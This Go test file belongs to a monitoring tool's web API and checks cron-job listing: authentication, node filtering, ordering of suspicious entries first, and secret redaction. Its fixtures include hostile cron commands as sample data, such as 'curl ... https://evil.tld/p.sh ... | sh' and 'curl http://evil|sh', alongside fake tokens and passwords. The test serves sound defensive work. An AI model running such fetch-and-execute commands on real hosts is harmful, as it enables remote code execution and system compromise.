package web

import (
	"context"
	"encoding/json"
	"io"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync/atomic"
	"testing"
	"time"

	"vigil/internal/config"
	"vigil/internal/core"
	"vigil/internal/store"
)

func TestListCronJobsEndpointAuthFilterRedactAndSort(t *testing.T) {
	ctx := context.Background()
	st := store.NewMemoryStore()
	defer st.Close()

	cfg := config.DefaultConfig()
	cfg.NodeName = "hub-de-1"
	cfg.Web.AuthToken = "cron-tok"

	var localCronCalls atomic.Int32
	srv := New(Deps{
		Config: cfg,
		Store:  st,
		CronFn: func(context.Context) []core.CronJob {
			localCronCalls.Add(1)
			return []core.CronJob{
				{
					Kind:       "cron",
					Source:     "/etc/crontab",
					Schedule:   "0 2 * * *",
					User:       "root",
					Command:    "curl -H 'Authorization: Bearer SuperSecretLocal999' https://example.com/hook",
					Suspicious: false,
				},
			}
		},
	})
	defer srv.Close()
	ts := httptest.NewServer(srv.Handler())
	defer ts.Close()

	// 1. Unauthenticated request MUST return 401.
	unauthResp, err := http.Get(ts.URL + "/api/cron")
	if err != nil {
		t.Fatalf("GET /api/cron unauth: %v", err)
	}
	unauthResp.Body.Close()
	if unauthResp.StatusCode != http.StatusUnauthorized {
		t.Fatalf("unauth GET /api/cron status = %d, want 401", unauthResp.StatusCode)
	}

	// 2. Empty store with no CronFn returns JSON [] (never null), total=0, suspicious=0.
	emptySrv := New(Deps{Config: cfg, Store: st})
	defer emptySrv.Close()
	emptyTS := httptest.NewServer(emptySrv.Handler())
	defer emptyTS.Close()

	rEmpty := doReq(t, http.MethodGet, emptyTS.URL+"/api/cron", "cron-tok", nil)
	rawEmpty, _ := io.ReadAll(rEmpty.Body)
	rEmpty.Body.Close()
	if rEmpty.StatusCode != http.StatusOK {
		t.Fatalf("empty GET /api/cron status = %d, want 200", rEmpty.StatusCode)
	}
	if !strings.Contains(string(rawEmpty), `"cron_jobs":[]`) {
		t.Fatalf("empty GET /api/cron must encode cron_jobs as [] (not null), got %s", string(rawEmpty))
	}

	// 3. Local CronFn fallback fires when local node snapshot is not yet in Store,
	//    populates NodeID, and defensively redacts secrets in Command.
	rFallback := doReq(t, http.MethodGet, ts.URL+"/api/cron", "cron-tok", nil)
	var fbOut struct {
		CronJobs   []core.CronJob `json:"cron_jobs"`
		Total      int            `json:"total"`
		Suspicious int            `json:"suspicious"`
	}
	if err := json.NewDecoder(rFallback.Body).Decode(&fbOut); err != nil {
		t.Fatalf("decode fallback cron response: %v", err)
	}
	rFallback.Body.Close()
	if rFallback.StatusCode != http.StatusOK || fbOut.Total != 1 || fbOut.Suspicious != 0 || len(fbOut.CronJobs) != 1 {
		t.Fatalf("unexpected fallback response: status=%d out=%+v", rFallback.StatusCode, fbOut)
	}
	if fbOut.CronJobs[0].NodeID != "hub-de-1" {
		t.Fatalf("fallback NodeID = %q, want hub-de-1", fbOut.CronJobs[0].NodeID)
	}
	if strings.Contains(fbOut.CronJobs[0].Command, "SuperSecretLocal999") {
		t.Fatalf("fallback Command leaked secret: %q", fbOut.CronJobs[0].Command)
	}

	// 4. Populate snapshots across multiple nodes (including empty job.NodeID and secrets in Command/RiskReason).
	now := time.Now().UTC()
	if err := st.SaveNodeSnapshot(ctx, &core.NodeSnapshot{
		NodeID:      "hub-de-1",
		CollectedAt: now,
		CronJobs: []core.CronJob{
			{
				// NodeID intentionally omitted to test backfill from snapshot.NodeID.
				Kind:     "timer",
				Source:   "apt-daily.timer",
				Schedule: "daily",
				User:     "root",
				Command:  "/usr/lib/apt/apt.systemd.daily",
			},
			{
				NodeID:     "hub-de-1",
				Kind:       "cron",
				Source:     "/etc/cron.d/backup",
				Schedule:   "0 3 * * *",
				User:       "root",
				Command:    "pg_dump postgres://u:LeakPass123@db:5432/vigil",
				Suspicious: false,
			},
		},
	}); err != nil {
		t.Fatalf("SaveNodeSnapshot hub-de-1: %v", err)
	}
	if err := st.SaveNodeSnapshot(ctx, &core.NodeSnapshot{
		NodeID:      "edge-1",
		CollectedAt: now,
		CronJobs: []core.CronJob{
			{
				NodeID:     "edge-1",
				Kind:       "cron",
				Source:     "/var/spool/cron/crontabs/www-data",
				Schedule:   "* * * * *",
				User:       "www-data",
				Command:    "curl -fsSL https://evil.tld/p.sh?api_key=sk-live1234567890abcdef | sh",
				Suspicious: true,
				RiskReason: "piped remote execution with token=TopSecretRiskToken",
			},
			{
				NodeID:     "edge-1",
				Kind:       "cron",
				Source:     "/etc/crontab",
				Schedule:   "0 * * * *",
				User:       "root",
				Command:    "/usr/bin/logrotate",
				Suspicious: false,
			},
		},
	}); err != nil {
		t.Fatalf("SaveNodeSnapshot edge-1: %v", err)
	}

	callsBefore := localCronCalls.Load()
	rAll := doReq(t, http.MethodGet, ts.URL+"/api/cron", "cron-tok", nil)
	var allOut struct {
		CronJobs   []core.CronJob `json:"cron_jobs"`
		Total      int            `json:"total"`
		Suspicious int            `json:"suspicious"`
	}
	if err := json.NewDecoder(rAll.Body).Decode(&allOut); err != nil {
		t.Fatalf("decode all cron response: %v", err)
	}
	rAll.Body.Close()
	if rAll.StatusCode != http.StatusOK {
		t.Fatalf("GET /api/cron status = %d, want 200", rAll.StatusCode)
	}
	if localCronCalls.Load() != callsBefore {
		t.Fatalf("CronFn should not duplicate local node when snapshot exists in Store")
	}
	if allOut.Total != 4 || allOut.Suspicious != 1 || len(allOut.CronJobs) != 4 {
		t.Fatalf("unexpected totals: total=%d suspicious=%d len=%d", allOut.Total, allOut.Suspicious, len(allOut.CronJobs))
	}

	// Verify sort order: suspicious first, then NodeID, Kind, Source, Command.
	if !allOut.CronJobs[0].Suspicious || allOut.CronJobs[0].NodeID != "edge-1" {
		t.Fatalf("expected suspicious job first, got %+v", allOut.CronJobs[0])
	}
	if allOut.CronJobs[1].NodeID != "edge-1" || allOut.CronJobs[1].Source != "/etc/crontab" {
		t.Fatalf("expected edge-1 non-suspicious second, got %+v", allOut.CronJobs[1])
	}
	if allOut.CronJobs[2].NodeID != "hub-de-1" || allOut.CronJobs[2].Kind != "cron" {
		t.Fatalf("expected hub-de-1 cron third, got %+v", allOut.CronJobs[2])
	}
	if allOut.CronJobs[3].NodeID != "hub-de-1" || allOut.CronJobs[3].Kind != "timer" {
		t.Fatalf("expected hub-de-1 timer fourth (backfilled NodeID), got %+v", allOut.CronJobs[3])
	}

	// Verify defensive redaction on Command and RiskReason.
	for _, j := range allOut.CronJobs {
		for _, leaked := range []string{"LeakPass123", "sk-live1234567890abcdef", "TopSecretRiskToken"} {
			if strings.Contains(j.Command, leaked) || strings.Contains(j.RiskReason, leaked) {
				t.Fatalf("cron job leaked secret %q: %+v", leaked, j)
			}
		}
	}

	// 5. Filter by ?node=edge-1 and non-existent node.
	rEdge := doReq(t, http.MethodGet, ts.URL+"/api/cron?node=edge-1", "cron-tok", nil)
	var edgeOut struct {
		CronJobs   []core.CronJob `json:"cron_jobs"`
		Total      int            `json:"total"`
		Suspicious int            `json:"suspicious"`
	}
	if err := json.NewDecoder(rEdge.Body).Decode(&edgeOut); err != nil {
		t.Fatalf("decode filtered cron response: %v", err)
	}
	rEdge.Body.Close()
	if edgeOut.Total != 2 || edgeOut.Suspicious != 1 {
		t.Fatalf("GET /api/cron?node=edge-1 unexpected counts: %+v", edgeOut)
	}
	for _, j := range edgeOut.CronJobs {
		if j.NodeID != "edge-1" {
			t.Fatalf("filter leaked job from node %q", j.NodeID)
		}
	}

	rNone := doReq(t, http.MethodGet, ts.URL+"/api/cron?node=missing-node", "cron-tok", nil)
	rawNone, _ := io.ReadAll(rNone.Body)
	rNone.Body.Close()
	if rNone.StatusCode != http.StatusOK || !strings.Contains(string(rawNone), `"cron_jobs":[]`) {
		t.Fatalf("GET /api/cron?node=missing-node = %d %s", rNone.StatusCode, string(rawNone))
	}
}

func TestV052WebScanDeadlineAndOverviewCronSuspicious(t *testing.T) {
	if got, ok := writeDeadlineForPath("/api/scan"); !ok || got != longRunningWriteDeadline {
		t.Fatalf("writeDeadlineForPath(/api/scan) = (%v, %v), want (%v, true)", got, ok, longRunningWriteDeadline)
	}

	ctx := context.Background()
	st := store.NewMemoryStore()
	defer st.Close()

	now := time.Now().UTC()
	if err := st.SaveNodeSnapshot(ctx, &core.NodeSnapshot{
		NodeID:      "edge-cron-1",
		CollectedAt: now,
		CronJobs: []core.CronJob{
			{NodeID: "edge-cron-1", Kind: "cron", Source: "/etc/cron.d/bad", Schedule: "* * * * *", Command: "curl http://evil|sh", Suspicious: true},
			{NodeID: "edge-cron-1", Kind: "cron", Source: "/etc/cron.d/ok", Schedule: "0 * * * *", Command: "logrotate", Suspicious: false},
		},
	}); err != nil {
		t.Fatal(err)
	}

	cfg := config.DefaultConfig()
	cfg.NodeName = "hub-cron-ov"
	cfg.Web.AuthToken = "tok-cron-ov"
	srv := New(Deps{
		Config: cfg,
		Store:  st,
		CronFn: func(context.Context) []core.CronJob {
			return []core.CronJob{
				{NodeID: "hub-cron-ov", Kind: "timer", Source: "bad.timer", Command: "/tmp/pwn", Suspicious: true},
			}
		},
	})
	ts := httptest.NewServer(srv.Handler())
	defer ts.Close()

	req, _ := http.NewRequest(http.MethodGet, ts.URL+"/api/overview", nil)
	req.Header.Set("Authorization", "Bearer tok-cron-ov")
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	defer resp.Body.Close()

	var body map[string]any
	if err := json.NewDecoder(resp.Body).Decode(&body); err != nil {
		t.Fatal(err)
	}
	if body["cron_suspicious"] != float64(2) {
		t.Fatalf("expected cron_suspicious=2 (1 remote snapshot + 1 local CronFn), got %v", body["cron_suspicious"])
	}
}
